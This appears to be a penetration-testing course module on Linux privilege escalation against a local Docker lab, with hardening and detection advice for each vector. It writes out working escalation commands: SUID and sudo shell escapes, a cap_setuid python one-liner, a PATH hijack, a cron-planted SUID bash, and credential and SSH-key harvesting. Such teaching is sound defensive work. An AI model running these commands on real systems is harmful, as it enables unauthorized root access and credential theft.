# Linux Privilege Escalation

Course: PEN-200 (Penetration Testing with Kali Linux) · Module 14 · Level 200 (OSCP)

> Official description: *Escalate your privileges and gain root-level access to fully compromised
> servers and critical infrastructure on Linux systems.*

You have a shell. It is almost never the shell you want. Initial access on a Linux host usually
lands you as an unprivileged service or application account — `www-data`, `apache`, a named app
user, or a low-value human account whose password you cracked (Module 12). **Privilege escalation**
is the discipline of turning that foothold into `root`, the account that owns the machine: all files,
all processes, every other user's secrets, and the pivot point for the rest of the network
(Modules 15, 17–19).

This module is the Linux counterpart to Module 13 (Windows privilege escalation), and the method is
the same shape — **enumerate exhaustively, then abuse one specific misconfiguration** — but the
mechanics are Linux-specific: the Unix permission model, SUID/SGID, POSIX capabilities, `sudo`, cron,
and the filesystem conventions where administrators leave credentials lying around. Unlike Windows,
almost everything you need is a normal file you can read, so disciplined enumeration pays off
immediately.

Two habits separate reliable operators from lucky ones. First, **enumerate before you exploit**:
most Linux local-root is a misconfiguration sitting in plain sight, and the person who reads the
whole `sudo -l`/SUID/cron picture first wins faster than the person who fires the first kernel
exploit they find. Second, **prefer the misconfiguration to the memory-corruption bug**: a sudo rule
or a writable cron script is deterministic and leaves the host intact; a kernel exploit is
version-fragile and can panic a production box. You will learn to *identify* kernel-exploit
candidates in this module, but you reach for them last.

## Learning objectives

By the end of this module you should be able to:

1. **Enumerate a Linux host for escalation paths** both manually (users, `sudo -l`, SUID/SGID,
   capabilities, cron, services, writable files, network, kernel/package versions) and with an
   automated script such as linPEAS, and read the output critically.
2. **Abuse SUID/SGID binaries and POSIX capabilities** to run code as another user, using GTFOBins
   techniques and understanding *why* `-p`, `setuid(0)` and `cap_setuid` matter.
3. **Exploit `sudo` misconfigurations** — passwordless or over-broad rules, and GTFOBins shell
   escapes from permitted programs — to execute commands as root.
4. **Escalate through scheduled tasks and writable resources** — world-writable cron scripts,
   writable directories in a privileged `PATH`, and writable service/unit files.
5. **Harvest credentials and SSH keys** from the filesystem (config backups, history files, world-
   readable private keys) and reuse them to pivot between accounts and escalate.
6. **Identify kernel-exploit candidates and NFS `no_root_squash` exposure** from version and
   configuration evidence — conceptually and safely — and explain the privilege model behind each.
7. **Describe detection and hardening** for every vector above (auditing SUID, locking down sudo,
   securing cron and keys).

## Background

### The Unix privilege model in one screen

Every process runs with a **real UID** (who you are), an **effective UID** (what you are allowed to
do right now), and a saved UID. `root` is UID 0 — the check for "can do anything" is literally
`euid == 0`. Privilege escalation is any trick that flips your effective UID (or GID) to 0, or to a
user who can then reach 0.

```
   foothold (student / www-data / app user,  uid != 0)
        |
        |  one misconfiguration gives code execution as another identity
        v
   +-------------------------------------------------------------+
   |  SUID/SGID  |  capabilities |  sudo  |  cron / writable  |   |
   |  binary     |  cap_setuid   |  rule  |  PATH / service   |   |
   +-------------------------------------------------------------+
        |              |             |              |
        +--------------+------+------+--------------+
                              v
                      euid 0  ==  root  ==  read /root, every secret, the whole box
                              |
                      (or) pivot: harvested creds/keys -> another user -> root
```

### Where escalation paths come from

A Linux box accumulates privilege-escalation paths the same way it accumulates cruft: an admin sets a
SUID bit "to make a script work", grants a developer passwordless `sudo vim` "just for now", drops a
world-writable maintenance script in cron, or restores a backup that leaves a private key readable.
None of these is a software vulnerability — they are **configuration mistakes**, and they are what you
hunt. The categories you will see again and again:

- **SUID/SGID binaries** — files that run with the *owner's* privileges regardless of who launches
  them. A SUID-root binary that can be made to execute arbitrary commands is instant root.
- **POSIX capabilities** — a finer-grained split of root's powers (e.g. `cap_setuid`, `cap_dac_read_search`,
  `cap_net_raw`). A binary with `cap_setuid+ep` can set its UID to 0 even without the SUID bit.
- **`sudo` rules** — `/etc/sudoers` entries that let your account run specific (or all) commands as
  root, often `NOPASSWD`. Many "safe-looking" programs can spawn a shell.
- **Scheduled tasks** — `cron` jobs running as root that execute a script or binary you can modify,
  or that resolve a command through a `PATH` you can write to.
- **Writable sensitive files** — service unit files, `/etc/passwd`, cron files, library paths,
  anything root reads or executes that you can edit.
- **Credentials at rest** — passwords in config/backup files, `.bash_history`, environment, and
  **SSH private keys** left readable; reused to become another (or the same) more-privileged user.
- **Kernel and NFS** — a kernel old enough for a public local-root exploit, or an NFS export with
  `no_root_squash` that lets a remote root write a SUID binary into the share.

### GTFOBins: the escalation cheat-sheet

Most SUID and sudo escalations come down to one question: *can this permitted program be made to run
an arbitrary command or shell?* [GTFOBins](https://gtfobins.github.io/) catalogues exactly that for
hundreds of Unix binaries — for each it lists how to abuse it in `SUID`, `Sudo`, `Capabilities`,
`File read`, `File write` and other contexts. When `sudo -l` says you can run `less`, `vim`, `find`,
`awk`, `tar`, `nmap`, `python`, or dozens of others, GTFOBins tells you the exact shell-escape. Learn
the *pattern* (programs that can shell out, read files, or write files are dangerous), and use
GTFOBins for the exact syntax.

### Why containers change the kernel/NFS story (and this lab)

The practical lab for this module is a Docker container, which is perfect for SUID, capabilities,
sudo, cron and credential vectors — they are all process- and filesystem-local. It is **not** a
place to run kernel exploits: a container shares the **host's** kernel, so `uname -r` reports the
host, a kernel exploit would attack *your own machine*, and NFS/root-squash needs a server you will
not stand up locally. This module therefore teaches kernel-exploit work and NFS `no_root_squash` at
the level the OSCP needs here — **identification and reasoning**, not firing an unreliable 0-day at a
box you care about. That is an honest limitation of the local lab, and it mirrors good field practice
(you identify the candidate, confirm the version, and only then decide whether the risk of running it
is acceptable).

## Technique walkthroughs

The lab target is `pen200-m14-target` (hostname `debian-fileserver`). You start as the unprivileged
user **`student`** and the objective is `/root/flag.txt` (mode `600`, root-only). Every command below
runs inside that target; nothing in this module ever touches a host you do not own.

### 1. Enumeration — manual first, then linPEAS

Start with the cheap, high-signal questions. You are building a list of *candidate* paths; you decide
which to fire later.

```bash
id; whoami                      # who am I, what groups (adm, sudo, docker, lxd all matter)
sudo -l                         # what may I run as root? (the single highest-value command)
uname -a; cat /etc/os-release   # kernel + distro -> kernel-exploit identification (ex. 6)
cat /etc/passwd                 # other users worth pivoting to; shells; UID 0 duplicates

# SUID / SGID binaries
find / -perm -4000 -type f 2>/dev/null          # SUID
find / -perm -2000 -type f 2>/dev/null          # SGID

# POSIX capabilities
getcap -r / 2>/dev/null

# scheduled tasks
cat /etc/crontab; ls -la /etc/cron.d /etc/cron.*; crontab -l 2>/dev/null

# writable things root touches
find / -writable -type d 2>/dev/null | grep -vE '^/proc|^/sys'   # writable dirs
ls -la /etc/sudoers.d /etc/systemd/system 2>/dev/null

# credentials at rest
ls -la /var/backups /srv /opt 2>/dev/null
grep -RiE 'pass|pwd|secret|key' /var/www /opt /srv 2>/dev/null | head
find / -name 'id_*' -o -name '*.bak' 2>/dev/null | grep -vE '^/proc'
cat ~/.bash_history 2>/dev/null
```

The two commands that most often end the hunt early are **`sudo -l`** and the **SUID find**. Read
every line of each.

**linPEAS** automates all of the above and scores findings by likelihood. It is a single, freely
licensed (GPL) Bash script from the PEASS-ng project. There is no package to install — you copy the
script in and run it:

```bash
# On your host: fetch a PINNED release (not "latest") so the run is reproducible.
#   https://github.com/peass-ng/PEASS-ng/releases   -> linpeas.sh from a tagged release
# Then push it into the container and run it:
docker cp linpeas.sh pen200-m14-target:/tmp/linpeas.sh
docker exec -it -u student pen200-m14-target bash -c 'chmod +x /tmp/linpeas.sh; /tmp/linpeas.sh -a | tee /tmp/linpeas.txt'
```

Read linPEAS output by colour: **red/yellow (99%)** entries are almost always real escalation paths —
SUID oddities, writable cron, sudo rules, readable keys. Treat it as a fast first pass, then confirm
each hit by hand. Do not let the tool think *for* you: it finds the SUID bit; you still have to know
the GTFOBins escape.

### 2. SUID/SGID binaries and capabilities

A **SUID** binary runs as its owner. If that owner is root and the program can execute commands, you
are root. The lab's SUID `find` is a classic GTFOBins entry:

```bash
ls -la /usr/bin/find                 # -rwsr-xr-x  (the 's' = SUID set)
find . -exec /bin/sh -p \; -quit     # find runs the shell; -p keeps the elevated euid
# id -> euid=0(root)
cat /root/flag.txt
```

The `-p` on the shell is essential: without it `bash`/`dash` drop privileges when real UID differs
from effective UID. Other frequently-seen SUID escapes (all on GTFOBins): `cp` (overwrite
`/etc/passwd`), `vim`/`nano` (`:!sh`), `awk`, `python`, `env`, `nmap --interactive`, `tar
--checkpoint-action=exec`.

**Capabilities** achieve the same without the SUID bit. The lab ships a copy of python with
`cap_setuid+ep`:

```bash
getcap -r / 2>/dev/null | grep setuid
#   /opt/tools/pyadmin = cap_setuid+ep
/opt/tools/pyadmin -c 'import os; os.setuid(0); os.system("/bin/bash")'
# id -> uid=0(root)
```

`cap_setuid` lets the process call `setuid(0)` itself; after that it is a normal root process. Watch
also for `cap_dac_read_search` / `cap_dac_override` (read/write any file — dump `/etc/shadow` or
`/root`), `cap_setgid`, and `cap_sys_admin`.

**Custom SUID binaries are the richest target.** A SUID-root program that calls a command by its
*relative* name trusts `PATH`, which you control — a **writable-PATH hijack**. The lab's `netcheck`
does `setuid(0); system("ps aux")`:

```bash
ls -la /usr/local/bin/netcheck       # -rwsr-xr-x root
cd /tmp
printf '#!/bin/bash\n/bin/bash -p\n' > ps && chmod +x ps   # our malicious "ps"
PATH=/tmp:$PATH /usr/local/bin/netcheck                     # netcheck runs OUR ps, as root
# id -> uid=0(root)
```

It works here only because `netcheck` calls `setuid(0)` *before* `system()`, giving the child a real
UID of 0 so the shell does not drop privileges. That detail — present it in your report — is why some
SUID-PATH bugs escalate and some do not.

### 3. sudo misconfigurations (GTFOBins)

`sudo -l` is the single best command on the box. It tells you precisely what you may run as root and
whether a password is needed. The lab grants:

```
student ALL=(ALL) NOPASSWD: /usr/bin/less /var/log/sysmonitor.log
```

`less` looks harmless — it is a pager — but GTFOBins lists it under *Sudo* because it can shell out:

```bash
sudo /usr/bin/less /var/log/sysmonitor.log
#   at the pager prompt, type:
!/bin/sh
# id -> uid=0(root)
cat /root/flag.txt
```

The lesson generalises: **any program that can run another program, read an arbitrary file, or write
an arbitrary file is dangerous under sudo.** `vim`/`nano` (`:!sh`), `find -exec`, `awk 'BEGIN{system(...)}'`,
`python -c`, `tar`, `man`, `apt` pre-invoke hooks, `git` pager, and dozens more each have a GTFOBins
*Sudo* recipe. Over-broad rules are worse: `(ALL) NOPASSWD: ALL` is game over, and even
`(ALL) NOPASSWD: /usr/bin/vi /etc/app.conf` is root (edit, then `:!sh`). Watch too for
`env_keep`/`LD_PRELOAD` and `sudo` versions vulnerable to CVEs (e.g. Baron Samedit, CVE-2021-3156) —
identify the version with `sudo --version`.

### 4. Cron jobs and writable PATH/service files

Root's scheduler will run your code if it executes anything you can modify. Enumerate what cron runs
and the permissions on each target:

```bash
cat /etc/crontab /etc/cron.d/*
ls -la /opt/maintenance/healthcheck.sh
#   -rwxrwxrwx 1 root root ... /opt/maintenance/healthcheck.sh   <- world-writable, run as root
```

A world-writable script executed by root's cron is a direct win. Append a line that gives you a
persistent root path, then wait for the next minute:

```bash
printf '\ncp /bin/bash /tmp/rootbash && chmod 4755 /tmp/rootbash\n' >> /opt/maintenance/healthcheck.sh
# wait up to 60s for cron
ls -la /tmp/rootbash            # -rwsr-xr-x root  (SUID bash dropped by root's cron)
/tmp/rootbash -p                # -p keeps euid=0
# id -> euid=0(root)
```

Dropping a **SUID copy of bash** is the cleanest cron payload — no listener, no network, survives the
cron run. Related variants to recognise:

- **Writable PATH in cron.** If a cron line sets `PATH=/some/writable/dir:...` and calls a command by
  bare name (`backup` not `/usr/bin/backup`), plant an executable of that name in the writable dir.
- **Writable directory, root-owned script.** If the *script* is not writable but its *directory* is,
  you may be able to replace the script wholesale.
- **Writable systemd unit / init script.** A `.service` file you can edit (or a writable
  `ExecStart=` target) runs as root on the next start/restart or reboot; `systemctl`/service-file
  abuse is the systemd analogue of cron abuse.

### 5. Credential and SSH-key harvesting, then pivoting

Not every path leads straight to root — many lead to a *better* user first. Linux hosts leak
credentials constantly: config backups, history files, environment dumps, and especially **SSH
private keys** left readable. The lab leaks both a password and a private key for `devops`:

```bash
# password in an old web-config backup (world-readable)
cat /var/www/html/config.php.bak | grep -i pass
#   $DB_PASS = 'D3v0ps_Summer2024!';   // reused for the system account

# a private key in a world-readable "backup"
ls -la /srv/backups/
cat /srv/backups/id_devops.bak        # an OpenSSH private key you can read
```

Reuse either to become `devops`, then escalate from there:

```bash
# via the harvested key (loopback SSH, published on host 127.0.0.1:2222)
chmod 600 id_devops.bak
ssh -i id_devops.bak devops@127.0.0.1 -p 2222
#   (or simply: su - devops   using the leaked password)

devops$ cat ~/user.txt            # PEN200-M14-USER{...} : proof of the pivot
devops$ sudo -l                   # devops may run vim as root with NOPASSWD
devops$ sudo /usr/bin/vim -c ':!/bin/sh'    # GTFOBins -> root
# id -> uid=0(root)
```

Where to look, generally: `~/.ssh/`, `/etc/ssh/`, `/var/backups`, `/opt`, `/srv`, web roots,
`~/.bash_history`, `.git-credentials`, `.netrc`, `.aws/credentials`, environment files, database
config, and any `*.bak`/`*.old`/`*.save`. A readable private key with a matching `authorized_keys`
entry is often the whole pivot. Always test harvested secrets for **reuse** across accounts — people
reuse passwords between the app DB and the system login constantly.

### 6. Identifying kernel and NFS escalation (conceptually, safely)

**Kernel exploits.** When no misconfiguration yields root, an out-of-date kernel might. The job here
is *identification*, not firing: pin the exact version and map it to known local-root CVEs, then
decide whether running a fragile exploit is worth the risk (on a client's production box it usually
is not).

```bash
uname -a                         # e.g. "4.4.0-116-generic ... x86_64"
cat /etc/os-release              # distro + version
cat /opt/notes/system-build.txt  # the lab's inventory artefact to reason about
```

A build string like *Ubuntu 16.04 / kernel 4.4.0-116* immediately suggests candidate families —
DirtyCOW (CVE-2016-5195), `AF_PACKET`/other 4.4 local-root, and later DirtyPipe (CVE-2022-0847) for
5.8+ kernels. You would confirm the exact affected range (the Module 09 matching discipline) before
trusting any PoC, and **read the exploit before running it** (Module 09 again). In *this* lab you do
not run them: a container shares the host kernel, so a kernel exploit here would attack your own
machine. Record the candidate CVE(s) and move on.

**NFS `no_root_squash`.** Normally an NFS server *squashes* a remote root to the unprivileged
`nobody`, so a client's root cannot write privileged files into the share. `no_root_squash` disables
that, letting a remote root keep UID 0 on the share:

```bash
cat /etc/exports
#   /srv/share  192.168.56.0/24(rw,sync,no_root_squash,no_subtree_check)
```

The abuse (on a real two-host setup, not in this container): from a box where you are root, mount the
export, drop a SUID-root binary into it, and execute it back on the target where the share lives —
UID 0 was preserved across the mount, so the SUID bit sticks:

```bash
# conceptual, requires a real NFS server + a second host you own:
mount -o rw <nfs-server>:/srv/share /mnt
cp /bin/bash /mnt/rootbash && chmod 4755 /mnt/rootbash   # written as uid 0 thanks to no_root_squash
# on the target: /srv/share/rootbash -p   -> root
```

You identify this from `/etc/exports` (on a server) or `showmount -e <host>` and the mount options
(from a client). The lab gives you the `/etc/exports` artefact to recognise and explain.

## Tools reference

| Tool | Purpose | Key flags / usage | One-line example |
|------|---------|-------------------|------------------|
| `sudo -l` | List what you may run as root | `-l` (list), `--version` (check for CVEs) | `sudo -l` |
| `find` | Locate SUID/SGID/writable files; also a SUID/sudo shell-escape | `-perm -4000`, `-perm -2000`, `-writable`, `-exec ... \;` | `find / -perm -4000 -type f 2>/dev/null` |
| `getcap` | List POSIX capabilities on files | `-r /` (recursive) | `getcap -r / 2>/dev/null` |
| `linpeas.sh` | Automated local enumeration & scoring (PEASS-ng, GPL) | `-a` (all checks); read by colour | `./linpeas.sh -a \| tee linpeas.txt` |
| GTFOBins | Lookup of SUID/sudo/cap shell-escapes | web; search the binary name | `less` → `!/bin/sh` under sudo |
| `getcap`/`setcap` | Inspect/understand capability bits | `cap_setuid+ep`, `cap_dac_read_search` | `getcap /opt/tools/pyadmin` |
| `crontab` / `cat /etc/cron*` | Discover scheduled root tasks | `crontab -l`, `/etc/crontab`, `/etc/cron.d/` | `cat /etc/cron.d/*` |
| `ssh` / `ssh-keygen` | Reuse harvested keys to pivot | `-i <key>`, key perms must be `600` | `ssh -i id_devops.bak devops@127.0.0.1 -p 2222` |
| `grep -RiE` | Hunt credentials at rest | `-R -i -E 'pass\|secret\|key'` | `grep -RiE 'pass\|secret' /var/www 2>/dev/null` |
| `uname` / `/etc/os-release` | Kernel & distro for CVE identification | `uname -a`; read os-release | `uname -a` |
| `showmount` / `/etc/exports` | Identify NFS exports & root-squash | `showmount -e <host>`; read exports | `cat /etc/exports` |

## Common pitfalls

- **Exploiting before enumerating.** The fastest root is usually already written in `sudo -l` or the
  SUID list. Firing a kernel exploit first wastes time and risks crashing the box.
- **Forgetting `-p` on the shell.** `find -exec /bin/sh \;`, SUID bash, and friends drop privileges
  without `-p`. You get a shell as yourself and conclude "it doesn't work". Always `-p`.
- **Reading the SUID bit but not knowing the escape.** linPEAS flags the binary; you still need the
  GTFOBins technique. "There's a SUID nmap" is useless if you don't know `nmap --interactive`.
- **Ignoring capabilities.** Capabilities give root-equivalent power with no SUID bit, so a plain
  `ls -la` looks normal. Always run `getcap -r /`.
- **Trusting `uname -r` inside a container.** It reports the *host* kernel. Never run a kernel
  exploit from a container, and never on a client box without weighing the crash risk.
- **Not testing credential reuse.** A password found in a web config is frequently the *system*
  password too, and keys are reused across accounts. Try harvested secrets everywhere.
- **Leaving the cron window.** Cron payloads fire on a schedule — wait the full interval (up to a
  minute here) before concluding the writable-script trick failed.
- **Running unvetted privesc scripts.** linPEAS is widely trusted and pinned here; random "auto-root"
  scripts from the internet are Module 09's problem — read before you run, even as an attacker.
- **Clobbering evidence / breaking the box.** Overwriting `/etc/passwd` or a service file without a
  backup can lock out the legitimate admin. Note what you change for the report and cleanup.

## Detection and mitigation

Every vector in this module is a configuration mistake, so every one has a concrete fix and a
detectable signature. Map findings to **MITRE ATT&CK T1548** (Abuse Elevation Control Mechanism:
`.001` Setuid/Setgid, `.003` Sudo and Sudo Caching), **T1053.003** (Scheduled Task/Job: Cron),
**T1068** (Exploitation for Privilege Escalation — kernel), and **T1552** (Unsecured Credentials).

**Harden SUID/SGID and capabilities.**
- Baseline and audit the SUID/SGID set: `find / -perm -4000 -o -perm -2000` on a known-good host,
  diff regularly, and alert on new entries (`auditd` rule on `chmod`/`setuid`). Remove the bit where
  it is not required; most binaries do not need it.
- Mount data/user filesystems `nosuid,nodev` so a planted SUID binary (the cron and NFS payloads
  above) cannot take effect there.
- Audit file capabilities with `getcap -r /`; grant the *narrowest* capability, never `cap_setuid`
  or `cap_sys_admin` on a general-purpose interpreter.

**Lock down sudo.**
- Grant the minimum: specific commands with fixed arguments, never `ALL`, and avoid programs that can
  shell out, read or write arbitrary files (`vim`, `less`, `find`, `awk`, `tar`, `python`, editors).
  If you must allow one, assume it is a root shell.
- Prefer requiring a password (drop `NOPASSWD`), set `Defaults requiretty`/`!visiblepw`, use
  `secure_path`, and avoid `env_keep` entries like `LD_PRELOAD`/`LD_LIBRARY_PATH`.
- Keep `sudo` patched (CVE-2021-3156 and similar are local-root). Log via `sudo` I/O logging and
  ship `auth.log`/`sudo` events to the SIEM; alert on `sudo -l` sprees and shell-escape patterns.

**Secure cron and services.**
- Cron scripts and their directories must be owned by root and **not** group/world-writable
  (`root:root 0755`/`0700`); audit `/etc/cron*`, `/var/spool/cron`, and every path a cron line
  touches. Alert on writes to cron files and to scripts cron runs.
- Set explicit absolute paths and a safe `PATH` in cron; never call bare command names.
- Systemd unit files and their `ExecStart` targets must be root-owned and non-writable; monitor
  `/etc/systemd/system` and `/lib/systemd/system` for changes.

**Protect credentials and keys.**
- No secrets in config backups, history, or web roots; `.bak`/`.old` files should never ship, and
  web roots must not serve them. SSH private keys are `600` and never world-readable or copied into
  shared backups. Rotate any key that was exposed.
- Enforce unique passwords across app and system accounts; a secrets manager beats files on disk.
- Detection: file-integrity monitoring and `auditd` watches on `~/.ssh`, `/etc/shadow`, backup
  directories, and web roots; alert on reads of other users' private keys and on new SSH logins from
  reused keys.

**Kernel and NFS.**
- Patch the kernel; track the exact version against a vulnerability feed so local-root CVEs are
  remediated. Where patching lags, use `kptr_restrict`, `kernel.yama.ptrace_scope`, and seccomp/MAC
  (AppArmor/SELinux) to raise the bar.
- NFS: always keep `root_squash` (the default), export the minimum with the narrowest host/subnet
  ACL, use `nosuid` on exports, and prefer Kerberos (`sec=krb5`) over host-based trust. Audit
  `/etc/exports` and alert on `no_root_squash`.
- Detection for kernel-exploit attempts: unexpected `dmesg`/oops entries, crashes, and anomalous
  `setuid(0)` by non-root processes caught by `auditd`/EDR.

## Key takeaways

- **Enumerate first.** `sudo -l`, the SUID list, capabilities, cron, and credential locations find
  most Linux local-root before you write a single exploit. linPEAS automates the pass; you still
  reason about the hits.
- **SUID/SGID and capabilities** run code as the owner — abuse them with GTFOBins, remember `-p`, and
  treat a SUID binary that calls commands by relative name as a writable-`PATH` win.
- **`sudo -l` is the highest-value command on the box.** Any permitted program that can shell out,
  read, or write arbitrary files is root; GTFOBins has the exact escape.
- **Cron and writable files** turn "root runs this later" into "root runs *my* code" — a SUID-bash
  drop is the cleanest payload.
- **Harvest and reuse credentials and SSH keys.** Many paths go *to a better user first*; test every
  secret for reuse, and a readable private key is often the whole pivot.
- **Kernel and NFS are identify-first.** Pin the version, map the CVE, understand `no_root_squash` —
  but weigh the risk and never fire a kernel exploit in a container or carelessly on a client box.
- Every vector maps to a one-line fix (remove the bit, tighten the rule, fix the permissions, rotate
  the key) — put those in the report, not just the exploitation.

## Further reading

- GTFOBins — <https://gtfobins.github.io/> (SUID, Sudo, Capabilities, File read/write escapes).
- PEASS-ng (linPEAS/winPEAS) — <https://github.com/peass-ng/PEASS-ng> (GPL-licensed enumeration).
- `man 7 capabilities`; Linux capabilities overview — <https://man7.org/linux/man-pages/man7/capabilities.7.html>.
- `sudoers(5)` manual — <https://www.sudo.ws/docs/man/sudoers.man/>; Qualys Baron Samedit advisory
  (CVE-2021-3156) — <https://www.qualys.com/2021/01/26/cve-2021-3156/baron-samedit-heap-based-overflow-sudo.txt>.
- `exports(5)` and NFS security — <https://man7.org/linux/man-pages/man5/exports.5.html>.
- DirtyCOW (CVE-2016-5195) — <https://dirtycow.ninja/>; DirtyPipe (CVE-2022-0847) —
  <https://dirtypipe.cm4all.com/>.
- MITRE ATT&CK: **T1548** Abuse Elevation Control Mechanism; **T1053.003** Scheduled Task/Job: Cron;
  **T1068** Exploitation for Privilege Escalation; **T1552.004** Unsecured Credentials: Private Keys.
- OWASP / CIS Linux benchmarks for hardening SUID, sudo, cron and SSH —
  <https://www.cisecurity.org/cis-benchmarks>.
